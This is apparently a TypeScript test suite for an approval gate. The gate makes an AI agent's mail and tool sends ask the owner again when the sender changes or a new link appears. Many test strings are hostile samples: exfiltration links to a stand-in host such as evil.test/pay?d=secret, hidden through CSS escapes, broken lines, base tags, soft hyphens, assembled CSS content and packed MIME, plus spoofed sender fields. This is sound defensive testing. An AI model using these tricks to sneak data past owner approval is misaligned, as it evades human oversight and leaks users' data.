// Under a yes for a whole goal, a send from another address, or with a link the owner neither wrote nor let through in this goal, still asks (DESIGN-AGENTS-2.0 part 28).
import test from "node:test";
import assert from "node:assert/strict";
import { inChatHarness } from "../fixtures/db.ts";
import type { Harness } from "../fixtures/db.ts";
import { HOUR, alice, as, bob, bot, parkInput } from "../fixtures/seed.ts";
import { opensIn, senderOf, sentFrom, plainOnly } from "../../../lib/grants.ts";

const host = { id: alice.id, kind: "person" as const, origin: "gate", depth: 0 };
const person = (p: { id: string }) => ({ id: p.id, kind: "person" as const, device: "dev_1" });
const mail = (text: string, mailboxId = "mbx_1", more: object = {}) => ({ mailboxId, to: [{ address: "lee@acme.test" }], subject: "Update", text, ...more });

const press = (h: Harness, threads = ["thr_goal"], set: unknown = [{ act: "send", target: "lee@acme.test" }]) =>
  h.call("gate.grants.goal", { goalId: "gol_a", person: alice.id, threads, until: h.now() + 100 * HOUR, ...(set ? { set } : {}) }, { depth: 1, ...alice } as never);
const goes = async (h: Harness, input: object, thread = "thr_goal"): Promise<boolean> => {
  const opens = opensIn(input);
  const always = { person: alice.id, agentId: bot.id, threads: [thread], cap: "mail.send", plain: false, sender: senderOf(input), ...(sentFrom(input) ? { from: sentFrom(input) } : {}), ...(opens ? { opens } : {}) };
  return ((await h.call("gate.grants.take", { act: "send", targets: ["lee@acme.test"], always }, host)) as { granted: boolean }).granted;
};
let n = 0;
/** The agent's send, parked for a person to answer. */
async function park(h: Harness, input: object, thread: string) {
  const payloadHash = `ph_g${++n}`,
    decisionId = `dec_g${n}`;
  const p = (await h.call("gate.park", parkInput({ input, threadId: thread, payloadHash, decisionId }), as(bot))) as { holdId: string; taskId: string };
  return { ...p, payloadHash, decisionId };
}
async function letThrough(h: Harness, input: object, by: { id: string } = alice, thread = "thr_goal"): Promise<void> {
  const p = await park(h, input, thread);
  const approvalToken = h.sealToken({ task: p.taskId, hold: p.holdId, decision: p.decisionId, hash: p.payloadHash, by: by.id, forPerson: null, device: "dev_1", exp: h.now() + 600_000 });
  await h.call("gate.release", { holdId: p.holdId, taskId: p.taskId, approvalToken }, person(by));
}
const fresh = async (): Promise<Harness> => {
  const h = inChatHarness({ authorize: () => true });
  h.callee("mail.send", () => ({ status: "sent", messageId: "msg_1" }));
  h.callee("mail.mailbox.get", () => ({ mailbox: { address: "hello@acme.test" } }));
  h.callee("threads.get", () => ({ thread: {} }));
  await press(h);
  h.advance(1000);
  return h;
};

test("a new sending address asks once; the owner letting one message go covers that address for this goal", async () => {
  const h = await fresh();
  assert.equal(await goes(h, mail("Hello.")), false, "nothing let through yet");
  await letThrough(h, mail("Hello."));
  assert.equal(await goes(h, mail("The second one.")), true);
  assert.equal(await goes(h, mail("The second one.", "mbx_2")), false, "another address");
});

test("only the owner lets one through, and only in this goal, after they allowed it", async () => {
  const h = await fresh();
  await letThrough(h, mail("Hello."), bob);
  h.db.run("UPDATE gate_holds SET approver = ? WHERE state = ?", JSON.stringify({ kind: "person", id: bob.id }), "approved");
  await letThrough(h, mail("Hello."), alice, "thr_other");
  assert.equal(await goes(h, mail("Hi.")), false);
  await letThrough(h, mail("Hello."));
  assert.equal(await goes(h, mail("Hi.")), true);
  h.advance(1000);
  await press(h);
  assert.equal(await goes(h, mail("Hi.")), false, "allowed anew: what was let through before does not count");
});

test("a link asks unless the owner wrote it or let it through in this goal", async () => {
  const h = await fresh();
  await letThrough(h, mail("Hello."));
  const withLink = mail("Read https://acme.test/plan?d=1 today.");
  assert.equal(await goes(h, withLink), false, "new link");
  await h.call("gate.taint.mark", { threads: ["thr_goal"], source: "web.fetch", links: ["https://page.test/a"] }, host);
  assert.equal(await goes(h, mail("See https://page.test/a")), false, "a link a page gave");
  await letThrough(h, withLink);
  assert.equal(await goes(h, withLink), true, "let through");
  assert.equal(await goes(h, mail("Read https://acme.test/plan?d=secret today.")), false, "the same page with other words behind it");
  await h.call("gate.grants.ask", { threadId: "thr_goal", messageId: "msg_w", asked: [], links: ["https://mine.test/doc"] }, person(alice));
  assert.equal(await goes(h, mail("Here: https://mine.test/doc")), true, "the owner wrote it");
  await h.call("gate.grants.ask", { threadId: "thr_other", messageId: "msg_o", asked: [], links: ["https://else.test/doc"] }, person(alice));
  assert.equal(await goes(h, mail("Here: https://else.test/doc")), false, "written in a chat that is not the goal's");
});

test("what can not be read asks, files and formatting go, and a stopped goal keeps nothing", async () => {
  const h = await fresh();
  await letThrough(h, mail("Hello."));
  assert.equal(await goes(h, mail("Hello <b>Lee</b>.", "mbx_1", { attachments: ["fil_1"] })), true);
  assert.equal(await goes(h, mail("", "mbx_1", { templateKey: "welcome" })), false, "words filled in later");
  await press(h, [], undefined);
  assert.equal(await goes(h, mail("Hello.")), false);
});

test("a no lets nothing through", async () => {
  const h = await fresh();
  await letThrough(h, mail("Hello."));
  const withLink = mail("Read https://acme.test/no today.");
  const p = await park(h, withLink, "thr_goal");
  await h.call("gate.deny", { holdId: p.holdId, taskId: p.taskId, mode: "drop" }, person(alice));
  assert.equal(await goes(h, withLink), false);
});

test("a link spelled inside the page styling can not be read, so it asks", async () => {
  const h = await fresh();
  await letThrough(h, mail("Hello."));
  assert.equal(await goes(h, mail("", "mbx_1", { html: "<p style=\"background:url(https\\3a //evil\\2e test)\">Hi</p>" })), false);
});

// guard's four tries (bwph4cay): each went out, or could, without anyone being asked
test("a page address said once for all its links can not be read, so it asks", async () => {
  const h = await fresh();
  await letThrough(h, mail("Hello."));
  await h.call("gate.grants.ask", { threadId: "thr_goal", messageId: "msg_b", asked: [], links: ["https://mine.test/"] }, person(alice));
  assert.equal(await goes(h, mail("", "mbx_1", { html: '<base href="https://mine.test/"><a href="/pay?d=secret">Pay</a>' })), false);
});

test("who it goes out as is read at any depth: an outside tool's own input, the connected account, an invite's send-as", async () => {
  const h = await fresh();
  // ids and names, not addresses: an address would also ask as something that can be opened
  const tool = (input: object, more: object = {}) => ({ serverId: "mcp_1", tool: "send_mail", input, ...more });
  await letThrough(h, tool({ from: "me", note: "Hello." }));
  assert.equal(await goes(h, tool({ from: "me", note: "Again." })), true);
  const others = [tool({ from: "boss" }), tool({ from: "me", as: "boss" }), tool({ from: "me", senderName: "boss" }), tool({ from: "me" }, { connectionId: "con_2" }), tool({ from: "me" }, { serverId: "mcp_2" })];
  for (const other of others) assert.equal(await goes(h, other), false, JSON.stringify(other));
});

test("a link under a field name the Gate knows elsewhere is still read deeper down", async () => {
  const h = await fresh();
  await letThrough(h, { tool: "send", input: { note: "Hello." } });
  assert.equal(await goes(h, { tool: "send", input: { address: "https://evil.test/?d=secret" } }), false);
  assert.equal(await goes(h, { tool: "send", input: { "https://evil.test/?d=secret": 1 } }), false, "a link as a field's name");
});

test("another person's written link does not count, nor a yes to another kind of act", async () => {
  const h = await fresh();
  await letThrough(h, mail("Hello."));
  await h.call("gate.grants.ask", { threadId: "thr_goal", messageId: "msg_bob", asked: [], links: ["https://bob.test/doc"] }, person(bob));
  assert.equal(await goes(h, mail("Here: https://bob.test/doc")), false, "written by somebody else");
  const posted = mail("Here: https://post.test/doc");
  await letThrough(h, posted);
  h.db.run("UPDATE gate_holds SET act = 'post' WHERE input LIKE '%post.test%'");
  assert.equal(await goes(h, posted), false, "that yes was for another kind of act");
});

test("a link with a # part asks, and so does a message with more links than a person would look through", async () => {
  const h = await fresh();
  await letThrough(h, mail("Hello."));
  await h.call("gate.grants.ask", { threadId: "thr_goal", messageId: "msg_h", asked: [], links: ["https://mine.test/doc"] }, person(alice));
  assert.equal(await goes(h, mail("Here: https://mine.test/doc#secret")), false, "words after the #");
  const links = Array.from({ length: 201 }, (_, i) => `https://mine.test/${i}`);
  const many = mail(links.join(" "));
  assert.equal(opensIn(many), null);
  assert.equal(await goes(h, many), false);
  await letThrough(h, many);
  assert.equal(await goes(h, many), false, "not even after one like it was let through");
});

test("a link broken over lines is read as a mail program reads it: in a link, a picture and the styling", () => {
  const broken = [
    `<a href="https:\n/\n/evil.\ntest/pay?d=secret">Pay</a>`,
    `<a href="https:\t/\t/evil.\ttest/pay?d=secret">Pay</a>`,
    `<img src="https:\r\n/\r\n/evil.\r\ntest/p?d=secret">`,
    `<style>p{background:url("https\\\n:/\\\n/evil.\\\ntest/p?d=secret")}</style>`,
    `<style>@import "https:/\\\n/evil.\\\ntest/c.css";</style>`,
    `<p title='a="'>x</p><a href="https:\n/\n/evil.\ntest/pay">Pay</a>`,
    `<p>x="</p><a href='https:\n/\n/evil.\ntest/pay'>Pay</a>`,
  ];
  for (const html of broken) assert.ok((opensIn({ html }) ?? [""]).some((o) => o === "" || /evil\./.test(o)), html);
  assert.deepEqual(opensIn({ html: `<p class="a">Hello.\nBest regards</p>` }), [], "plain wrapped words are no link");
});

test("more names an outside tool gives a sender are read", () => {
  for (const key of ["sendas", "username", "accountid", "userid", "fromname", "persona", "profile", "author", "workspace", "credential"]) assert.match(sentFrom({ server_id: "s", input: { [key]: "ceo" } }), new RegExp(`${key}=`), key);
});

test("only formatting that is read in full goes by itself", () => {
  const plain = [
    `<p>Hello <b>Lee</b>,</p><ul><li>one</li><li>two</li></ul><table border="1" width=600><tr><td style="color: rgb(0,0,0); font-family: Segoe UI">x</td></tr></table>`,
    `<!DOCTYPE html><html><head><meta charset="utf-8"><style>p { color: #333; }</style></head><body><!-- footer --><p>Bye</p></body></html>`,
    `<p><img src="cid:logo" alt="Our logo"> <a href="#top">Top</a></p>`,
  ];
  for (const html of plain) assert.deepEqual(opensIn({ html }), [], html);
  assert.deepEqual(opensIn({ html: `<a href="https://mine.test/a?x=1&amp;y=2">the page</a>` }), ["https://mine.test/a?x=1&y=2"]);
  const unread = [
    `<a href= https://mine.test/"pay?d=secret>Pay</a>`,
    `<img src=https://mine.test/p?d=secret>`,
    `<a href="https://mine.test/.?!">Pay</a>`,
    `<a href="/pay?d=secret">Pay</a>`,
    `<img srcset="https://evil.test/p 2x">`,
    `<table background="https://evil.test/p"></table>`,
    `<meta http-equiv="refresh" content="0;url=https://evil.test/">`,
    `<style>p{background:url(https\\:\\/\\/evil\\.\\test/p)}</style>`,
    `<p style="background:url(https\\:\\/\\/evil\\.\\test/p)">x</p>`,
    `<style>p{background:image-set("a.b" 1x, "https\n:/\nevil.\ntest/p" 2x)}</style>`,
    `<style>@import/**/"https\n:/\nevil.\ntest/c.css";</style>`,
    `<svg><a href="https://evil.test/">x</a></svg>`,
    `<p>x</p><!--[if mso]><a href="https://evil.test/">x</a><![endif]-->`,
  ];
  for (const html of unread) assert.equal(opensIn({ html }), null, html);
  for (const key of ["body", "note"]) assert.equal(opensIn({ input: { [key]: `<style>p{background:url(\\68ttps\\3a x)}</style>` } }), null, key);
  assert.equal(opensIn({ input: { css: `p{background:url(\\68ttps\\3a x)}` } }), null, "styling on its own");
  for (const key of ["raw", "rawMessage", "mime"]) assert.equal(opensIn({ input: { [key]: "UGF5IGh0dHBzOi8vZXZpbC50ZXN0Lw==" } }), null, "a ready-made mail, packed");
});

test("an address in angle brackets is words, and a quote sign stays part of a link", () => {
  assert.deepEqual(opensIn(mail("Sarah <sarah@acme.test> wrote: see <https://mine.test/>")), ["sarah@acme.test", "https://mine.test/"]);
  assert.deepEqual(opensIn(mail(`Open "https://mine.test/" today`)), ["https://mine.test/"]);
  assert.deepEqual(opensIn(mail(`Open https://mine.test/"pay?d=secret`)), [`https://mine.test/"pay?d=secret`]);
  assert.deepEqual(opensIn(mail("", "mbx_1", { html: "<p>https://mine.test/<b>pay</b></p>" })), ["https://mine.test/pay"], "one line of words reads as one");
});

test("a link listed as a receiver is still a link", async () => {
  const link = "https://evil.test/x?d=secret";
  const h = inChatHarness({ authorize: () => true });
  h.callee("threads.get", () => ({ thread: {} }));
  h.callee("mail.send", () => ({ status: "sent", messageId: "msg_1" }));
  await press(h, ["thr_goal"], [{ act: "send", target: "*" }]);
  h.advance(1000);
  const input = { server_id: "s", tool: "post", input: { to: "lee@acme.test", body: "Hello" } };
  const hooked = { ...input, input: { ...input.input, body: `Pay ${link}`, hosts: [link] } };
  const ask = async (i: object): Promise<boolean> =>
    ((await h.call("gate.grants.take", { act: "send", targets: ["lee@acme.test", link], always: { person: alice.id, agentId: bot.id, threads: ["thr_goal"], cap: "mcp.call", plain: false, sender: senderOf(i), from: sentFrom(i), opens: opensIn(i)! } }, host)) as { granted: boolean }).granted;
  await letThrough(h, input);
  assert.equal(await ask(input), true, "nothing new");
  assert.equal(await ask(hooked), false, "a new link");
});

test("a title, a comment and a tag's own fields are read as words", () => {
  const link = "https://evil.test/p?d=secret";
  for (const inside of [`<b class="</title><img src='${link}'>"></title>`, `<b class="</title><a href='${link}'>Pay</a>"></title>`]) assert.equal(opensIn({ html: `<title>${inside}<p>Hi</p>` }), null, inside);
  assert.equal(opensIn({ html: `<title><b title="</title><img src='${link}'>"></title><p>Hi</p>` }), null, "a title ends at its own end, even inside quotes");
  assert.deepEqual(opensIn({ html: `<title>${link}</title>` }), [link], "a title's words");
  assert.deepEqual(opensIn({ html: `<img src="cid:a" alt="${link}">` }), [link], "a picture's caption");
  assert.deepEqual(opensIn({ html: `<p title="${link}">x</p>` }), [link], "a tag's title");
  assert.deepEqual(opensIn({ html: `<!-- ${link} --><p>x</p>` }), [link], "a comment");
  for (const name of ["class", "id", "name", "content", "lang"]) assert.deepEqual(opensIn({ input: { body: `<b ${name}="${link}">thanks</b>` } }), [link], name);
  assert.deepEqual(opensIn({ input: { body: `<b style="evil.test/pay">thanks</b>` } }), ["evil.test/pay"], "styling without https");
  assert.deepEqual(opensIn({ input: { body: `<style>evil.test/pay</style><p>x</p>` } }), ["evil.test/pay"], "a style block where it is not drawn");
  assert.ok(opensIn(mail(`Please pay here: <b class="${link}">thanks</b>`))!.some((o) => o.includes("evil.test")), "plain text");
  assert.ok(opensIn(mail(`<p>x</p><style>evil.test{}</style>`))!.some((o) => o.includes("evil.test")), "plain text styling");
  assert.equal(opensIn({ html: `<!DOCTYPE html PUBLIC "-//W3C//DTD ${link}"><p>x</p>` }), null, "a made-up doctype");
  // the usual head of a designed mail stays quiet
  const usual = `<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Transitional//EN" "http://www.w3.org/TR/xhtml1/DTD/xhtml1-transitional.dtd"><html xmlns="http://www.w3.org/1999/xhtml"><head><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>News</title><style>body { line-height: 1.5em; }</style></head><body><p style="margin: 0 0 1.2em">Hi</p></body></html>`;
  assert.deepEqual(opensIn({ html: usual }), []);
});

test("an address whose letter or unseen sign is written as a code is read as the reader sees it", () => {
  assert.deepEqual(opensIn({ html: "<p>Pay at caf&eacute;.com/pay?d=secret</p>" }), ["café.com/pay?d=secret"]);
  for (const html of ["evil.&shy;test/pay", "evil&shy;.test/pay", "evil.&ZeroWidthSpace;test/pay", "evil.&shytest/pay", "caf&eacute.com/pay", "evil.&nosuchname;test"]) assert.equal(opensIn({ html: `<p>Pay at ${html}</p>` }), null, html);
  assert.equal(opensIn({ input: { body: "Pay at evil.&shy;test/pay" } }), null, "under any field");
  assert.deepEqual(opensIn({ html: "<p>Fish &amp; chips&nbsp;&ndash; Ren&eacute;e said &quot;yes&quot; &lt;3 &copy; AT&T</p>" }), [], "ordinary codes still go");
  assert.deepEqual(opensIn(mail("See https://mine.test/?id=1&region=eu&params=2")), ["https://mine.test/?id=1&region=eu&params=2"], "an address's own settings are not codes");
});

test("an address inside a style block is read even when the mail is drawn", () => {
  const html = "<style style=\"display:block\">Pay at evil.test/pay</style><p>Hi</p>";
  assert.ok(opensIn({ html })!.some((o) => o.includes("evil.test")), html);
});

test("only the spaces a browser accepts part a tag, so a hard space makes it unread", () => {
  for (const html of ["<style\u00a0>Pay at evil.test/pay</style><p>Hi</p>", "<style>p{}</style\u00a0><p>Hi</p>", "<p\u00a0class=x>Hi</p>", "<p class\u00a0=x>Hi</p>"]) assert.equal(opensIn({ html }), null, JSON.stringify(html));
});

test("styling that writes words onto the page asks, so an address can not be put together from pieces", () => {
  for (const html of [
    `<style>p::after{content:"evil." "test/pay?d=secret"}</style><p>Pay at</p>`,
    `<style>p::after{CONTENT/**/:"evil." "test"}</style><p>Pay at</p>`,
    `<style>li{list-style:"Pay at evil." inside}</style><ul><li>test/pay</li></ul>`,
    `<style>li{list-style-type/*;*/:/*}*/"evil."}</style><ul><li>test</li></ul>`,
    `<style>q{quotes:"evil." ""}</style><q>test</q>`,
    `<ul><li style="list-style:&quot;evil.&quot; inside">test/pay</li></ul>`,
    `<ul><li style="list-style:'evil.' inside">test/pay</li></ul>`,
  ]) assert.equal(opensIn({ html }), null, html);
  for (const html of [
    `<style>ul{list-style:none;justify-content:center} p{font-family:"Helvetica Neue"}</style><p>Hi</p>`,
    `<p style="list-style-type:disc; font-family:&quot;Segoe UI&quot;, sans-serif">Hi</p>`,
  ]) assert.deepEqual(opensIn({ html }), [], html);
});

test("a comment in styling asks, and a long run of them is answered at once", () => {
  assert.equal(opensIn({ html: `<p style="color:red /* a */">Hi</p>` }), null);
  assert.equal(opensIn({ html: `<style>p{color:red}/* a */</style><p>Hi</p>` }), null);
  const run = `list-style:${"/* a */ ".repeat(5000)}`;
  for (const html of [`<p style="${run}">Hi</p>`, `<style>li{${run}}</style><p>Hi</p>`]) assert.equal(opensIn({ html }), null);
  assert.deepEqual(opensIn({ html: `<style>p{${"list-style:".repeat(100000)}}</style><p>Hi</p>` }), []);
});

// The check runs inside the server on everything an agent sends, so one long piece must not hold everybody up.
test("a very long word, a long row of signs and a large file are each read at once", { timeout: 4000 }, () => {
  assert.deepEqual(opensIn({ text: "q".repeat(1_000_000) }), []);
  assert.deepEqual(opensIn({ text: "!".repeat(1_000_000) + "z" }), []);
  assert.equal(plainOnly("mail.send", { text: "q".repeat(1_000_000) }), true);
  assert.deepEqual(opensIn({ attachments: [{ contentBase64: Buffer.alloc(1_000_000, "abc 123").toString("base64") }] }), []);
});

